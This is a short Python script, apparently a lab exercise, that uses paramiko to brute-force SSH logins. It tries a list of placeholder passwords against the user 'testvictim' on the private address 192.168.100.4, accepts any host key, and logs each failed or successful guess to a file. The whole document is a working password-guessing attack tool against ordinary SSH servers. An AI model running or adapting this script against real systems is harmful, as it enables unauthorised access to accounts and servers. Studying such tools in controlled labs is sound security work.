import paramiko
import time

passwords = ["Testing1","Testing2","Testing3","Testing4","Testing5","Testing6","Testing20"]

log = open("brute_log.txt","a")
for password in passwords:

  client = paramiko.SSHClient()
  #must include so set_missing_host_key_policy exception is not raised autoaddpolicy accepts any host key
  client.set_missing_host_key_policy(paramiko.AutoAddPolicy())

  try:
    client.connect(
      hostname="192.168.100.4", 
      username="testvictim",
      password=password,
      #set to false to ensure only passwords are tested and false positives are not raised
      look_for_keys=False,
      allow_agent=False
      )
    print("Success, server connected\n")
    log.write(f"\n{password} is the right password\n")
    break
      
  except paramiko.AuthenticationException:
    print("failed, authentication rejected\n")
    log.write(f"{password} is not the right password\n")
    time.sleep(1)
  
  except paramiko.SSHException:
    print("Connection Error")
    log.write("There was a connection error")

  finally:
    client.close()

log.close()